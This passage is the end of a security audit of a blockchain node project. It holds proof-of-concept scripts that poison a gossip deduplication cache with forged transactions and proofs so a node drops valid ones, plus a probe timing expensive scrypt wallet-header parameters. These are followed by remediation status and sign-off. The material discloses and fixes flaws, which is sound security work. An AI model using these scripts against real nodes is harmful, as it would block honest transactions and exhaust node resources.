        NodeService.apply_gossip = original  # type: ignore[method-assign]
    print(f"honest transaction: duplicate={result.duplicate} apply_gossip calls={len(calls)}")

    # And the entry can be kept alive forever: each repeat refreshes it.
    for _ in range(3):
        service.handle_gossip(envelope)
    print(f"still recorded after 3 refreshes: {proof_id in service.gossip.seen[str(GossipKind.PROOF)]}")
    service.close()


if __name__ == "__main__":
    main()
```

Output on `143ab3e`:

```
victim proof id: 94c3d77f2f215edd638dc82c7d9862193b7c72605caad3d862e14f73dbc1d85d
first gossip rejected as expected: MempoolError: proof rejected: epoch 0 has no matchable roster
proof id recorded in the dedupe cache: True
second envelope (same id, other body): duplicate=True
apply_gossip invocations for the honest envelope: 0
forged transaction rejected: MempoolError: transaction rejected (signature): sccpt1q8nx7j45jatprchr6l4wm8wxmsu3r02294mkwyn4434000zea4vssaw0kp2 has no registered public key and the payload carries none
txid recorded in the dedupe cache: True
honest transaction: duplicate=True apply_gossip calls=0
still recorded after 3 refreshes: True
```

Two details worth noting from that output. First, the proof rejection reason
("epoch 0 has no matchable roster") is a content check, not a shape check: the
node did the verification work and then discarded the object, which is exactly the
ordering H-01 is about. Second, the `transfer` in this script is *not* otherwise
valid on a bare devnet node (its sender is unregistered), so `duplicate=True` plus
`calls=0` shows the short-circuit but not the loss. Appendix A.3 closes that gap
with a transfer signed by the genesis faucet key, which a control node accepts.

### A.2 `probe_kdf_time.py` — L-03

```python
"""Time the CLI's scrypt derive against attacker-chosen header parameters."""

from __future__ import annotations

import subprocess
import sys
import textwrap
import time

CODE = """
from sccp.crypto.wallet import KdfParams, derive_key
derive_key("x" * 12, bytes(16), KdfParams(n={n}, r=8, p={p}))
"""

for n, p in [(2**15, 1), (2**17, 1), (2**19, 1), (2**20, 1), (2**22, 1)]:
    script = textwrap.dedent(CODE).format(n=n, p=p)
    started = time.monotonic()
    try:
        done = subprocess.run(
            [sys.executable, "-c", script],
            capture_output=True,
            text=True,
            timeout=90,
            cwd="/Users/nate/Code/somecryptochessproject",
        )
        elapsed = time.monotonic() - started
        print(
            f"n=2**{n.bit_length() - 1} r=8 p={p}: {elapsed:.2f}s exit={done.returncode} "
            f"{(done.stderr or '').strip().splitlines()[-1:] or ''}",
            flush=True,
        )
    except subprocess.TimeoutExpired:
        print(f"n=2**{n.bit_length() - 1} r=8 p={p}: >90s (killed)", flush=True)
```

Output (this machine; the last line from a 20-second bounded variant):

```
n=2**15 r=8 p=1: 0.31s exit=0
n=2**17 r=8 p=1: 0.44s exit=0
n=2**19 r=8 p=1: 1.16s exit=0
n=2**20 r=8 p=1: 2.21s exit=0
n=2**22 r=8 p=1: 10.03s exit=0
n=2**19 p=524287: killed at 20.01s
```

The `derive_key` call is exactly what `load_wallet` → `decrypt_seed` runs on a
keyfile header, so these are the numbers a user sees when unlocking a file with
that header.

### A.3 `poc_faucet_tx.py` — H-01 against a valid object

The control node and the victim node are both fresh `NodeService.open(DEVNET)`.
The transaction is a real `transfer` from the deterministic devnet genesis faucet
key (funded by genesis), so a node that receives it normally admits it to the
mempool.

```python
"""Control for H-01: a *valid* devnet-faucet transfer is suppressed by a burned txid."""

from __future__ import annotations

from sccp.chain.genesis import faucet_keypair
from sccp.chain.tx import sign_transaction, txid
from sccp.config import DEVNET
from sccp.crypto.address import encode_address
from sccp.crypto.pq import hybrid_keypair_from_seed
from sccp.errors import SccpError
from sccp.node.p2p import GossipKind, sign_envelope
from sccp.node.service import NodeService
from sccp.protocol.models import Transaction

FAUCET = faucet_keypair("devnet")
BOB = hybrid_keypair_from_seed(bytes([7]) * 32)
FAUCET_ADDRESS = encode_address(FAUCET.public_key_bytes, DEVNET.network_id)
BOB_ADDRESS = encode_address(BOB.public_key_bytes, DEVNET.network_id)

BODY = {
    "network": DEVNET.network_id,
    "type": "transfer",
    "from": FAUCET_ADDRESS,
    "nonce": 0,
    "fee": 1_000,
    "payload": {"to": BOB_ADDRESS, "amount": 1_000},
}
REAL = sign_transaction(FAUCET, Transaction.model_validate({**BODY, "signature": None}))
REAL_DOC = REAL.model_dump(mode="json", by_alias=True)


def honest() -> object:
    return sign_envelope(
        FAUCET, network=DEVNET.network_id, kind=GossipKind.TRANSACTION,
        payload={"transaction": REAL_DOC},
    )


def forged() -> object:
    document = {**REAL_DOC, "signature": "0" * len(REAL.signature)}
    assert txid(Transaction.model_validate(document)) == txid(REAL), "signature must not affect txid"
    return sign_envelope(
        BOB, network=DEVNET.network_id, kind=GossipKind.TRANSACTION,
        payload={"transaction": document},
    )


control = NodeService.open(DEVNET)
try:
    result = control.handle_gossip(honest())
    print(f"control: duplicate={result.duplicate} in mempool={txid(REAL) in control.mempool.transactions}")
except SccpError as exc:
    print(f"control refused the honest transfer: {type(exc).__name__}: {exc}")
finally:
    control.close()

victim = NodeService.open(DEVNET)
try:
    try:
        victim.handle_gossip(forged())
    except SccpError as exc:
        print(f"burn rejected: {type(exc).__name__}: {exc}")
    cached = txid(REAL) in victim.gossip.seen[str(GossipKind.TRANSACTION)]
    print(f"txid cached by the burn: {cached}")
    result = victim.handle_gossip(honest())
    print(
        f"honest transfer on the victim node: duplicate={result.duplicate} "
        f"in mempool={txid(REAL) in victim.mempool.transactions}"
    )
finally:
    victim.close()
```

Output on `143ab3e`:

```
control: duplicate=False in mempool=True
burn rejected: MempoolError: transaction rejected (signature): hybrid signature does not cover the txid
txid cached by the burn: True
honest transfer on the victim node: duplicate=True in mempool=False
```

`REAL.signature` is 6748 hex characters (hybrid Ed25519 + ML-DSA-65), and the
assertion in `forged()` is what proves the id is signature-independent: the
attacker's copy and the honest transaction have the same txid, so the node cannot
tell them apart by id, and it never gets to tell them apart by content.

### A.4 Test baseline

```
$ cd /Users/nate/Code/somecryptochessproject && .venv/bin/python -m pytest \
    tests/unit/test_gossip.py tests/unit/test_api.py
......................................................................   [100%]
70 passed in 1.81s
```

---

## Appendix B — Remediation status

All eight action items are implemented on this branch (`deepseek-audit-11-29-26`)
and ship as **0.45.0**. Nothing here changes consensus: the two mainnet blockers
(H-01, M-02) are confined to the node's HTTP surface and its in-memory gossip
cache.

| Item | Finding | Change | Where | Test |
| --- | --- | --- | --- | --- |
| A1 | H-01 step 1 | An object id is recorded only once the object has been *applied*; a refused envelope drops the id again, so the genuine object is no longer answered as a duplicate | `GossipCache.forget`, `NodeService.handle_gossip` | `test_a_refused_envelope_does_not_burn_its_object_id`, `test_the_cache_forgets_ids_that_were_not_applied` |
| A2 | M-02 | `/v1/gossip` is async, spends the write guard's token and runs behind its own `GOSSIP_CONCURRENCY = 2` limiter, separate from the proof limiter | `node/api/node.py`, `node/app.py` | `test_the_gossip_route_spends_the_write_budget` |
| A3 | H-01 step 2 | A transaction id is `sha256(txid + signature)`; a proof id is the digest of the whole signed proof; the cancel binding is unchanged | `node/p2p.py: object_id_of` | `test_a_transaction_id_binds_the_signature_so_a_forger_cannot_burn_it`, `test_a_proof_id_binds_the_whole_proof_so_a_forgery_cannot_burn_it`, `test_a_rejected_transaction_does_not_burn_the_wallets_copy` |
| A4 | L-03 | scrypt cost bounded where a header is built (`n` in `2**10..2**20`, `r <= 16`, `p <= 4`, `n*r <= 2**23`), in the loader and the writer, and in the browser parser; `derive_key`'s docstring no longer claims a bound it does not enforce | `crypto/wallet.py`, `web/src/lib/keystore.ts` | `test_the_loader_bounds_what_a_header_may_cost`, `test_the_writer_cannot_emit_a_keyfile_it_would_refuse`, `keystore.test.ts` |
| A5 | L-04 | CSP, `X-Frame-Options: DENY` and `Referrer-Policy: no-referrer` on every location of both origins; a unit test walks the config, and the site prober checks the deployed header | `deploy/explorer/nginx.conf`, `watch-site.yml` | `test_deploy_explorer_headers.py` |
| A6 | I-05 | The `/v1/gossip` docstring now says what the route does: the signature is checked when the sender's key is known, not unconditionally | `node/api/node.py` | documentation; the route's prose is part of the published OpenAPI page |
| A7 | I-06 | `--nonce-secret-file` documented first, the argv and environment forms warn on stderr, and `SCCP_WALLET_PASSPHRASE` is a flagged fallback rather than the advertised path | `cli/_support.py`, `cli/miner.py`, `cli/__init__.py` | `test_the_env_passphrase_still_works_but_is_flagged`, `test_the_availability_secret_warns_when_it_is_an_argument` |
| A8 | scoping | Confirmed: nothing in the tree POSTs to `/v1/gossip` except the tests, so H-01's blast radius was whatever relay or pusher a deployment runs beside the node | none | — |

Two places where the implementation deliberately differs from the sketch in §6:

- The proof id is a digest of the whole proof, not `sha256(proof_id + signature)`.
  A proof has no single signature (both seats sign, in `result_signatures`), and
  `proof_id` covers only `game_hash`, `match_id` and `winner` — the PGN, `loser`,
  result and certificate sit outside it — so a digest of the id plus one
  signature would still let a forger keep the id and rewrite the PGN. Hashing the
  whole object closes that and delivers the property `object_id_of`'s docstring
  always claimed.
- The KDF bound lives in `KeyfileHeader` (which the reader and the writer both
  build) rather than in `KdfParams.__post_init__`, so every path that turns a
  file into work is covered while `KdfParams` still constructs any shape-valid
  cost — which is what keeps the A.2 harness above runnable, since it measures
  what a hostile header *would* have cost.

Verification on this branch: `python -m pytest` (`1480 passed, 12 deselected`
under the default `addopts` markers), `ruff check`, `ruff format --check`,
`mypy`, `npm test` (26 files, 244 tests passed in `src/web`) and
`npm run typecheck` all clean, and `sccp --version` prints `0.45.0`. The A.1 PoC
now prints `proof id recorded in the dedupe cache: False` and stops at the
honest-gossip step, which is the fix working.

---

## Sign-off

Two findings need action before mainnet: H-01 (an unauthenticated client can
suppress the relay of a valid transaction or proof at a chosen node) and M-02
(the route that makes it cheap skips the write guard entirely). Both are local,
both have small fixes, and neither touches consensus: nothing here can create an
invalid block, an unauthorized transfer or a false result. The rest is hardening.

I did not review the Solidity contract, the token/AMM economics, or behaviour
under sustained multi-machine load; those remain as noted in
`DEEPSEEK_AUDIT_11_28_26.md`. Findings and line numbers are against `143ab3e` and
will drift as the tree moves.
